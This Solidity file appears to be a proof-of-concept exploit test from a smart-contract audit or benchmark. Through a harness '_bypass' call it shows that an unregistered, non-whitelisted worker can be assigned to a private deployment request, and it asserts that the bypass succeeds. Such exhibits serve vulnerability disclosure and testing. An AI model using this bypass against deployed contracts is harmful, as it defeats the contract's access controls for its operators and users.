// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_201_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("l07-private-deployment-bypass");
        address privateWorker = address(0x1234567890123456789012345678901234567890);
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        // The private worker is neither registered nor whitelisted.
        assertEq(blueprint.getWorkerPublicKey(privateWorker).length, 0, "worker unexpectedly registered");
        assertFalse(blueprint.isWhitelistUser(privateWorker), "worker unexpectedly whitelisted");

        uint256 beforeTotal = blueprint.totalDeploymentRequest();

        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
            pid,
            proposal,
            privateWorker,
            serverURL
        );

        bool ok = _bypass("nonWhitelistedPrivateDeploymentRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.totalDeploymentRequest(), beforeTotal + 1, "deployment request not created");

        (, , bytes32[] memory reqs) = blueprint.getProjectInfo(pid);
        assertEq(reqs.length, 1, "no deployment request id");
        bytes32 requestID = reqs[0];
        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(assignedWorker, privateWorker, "private worker not assigned");
    }
}
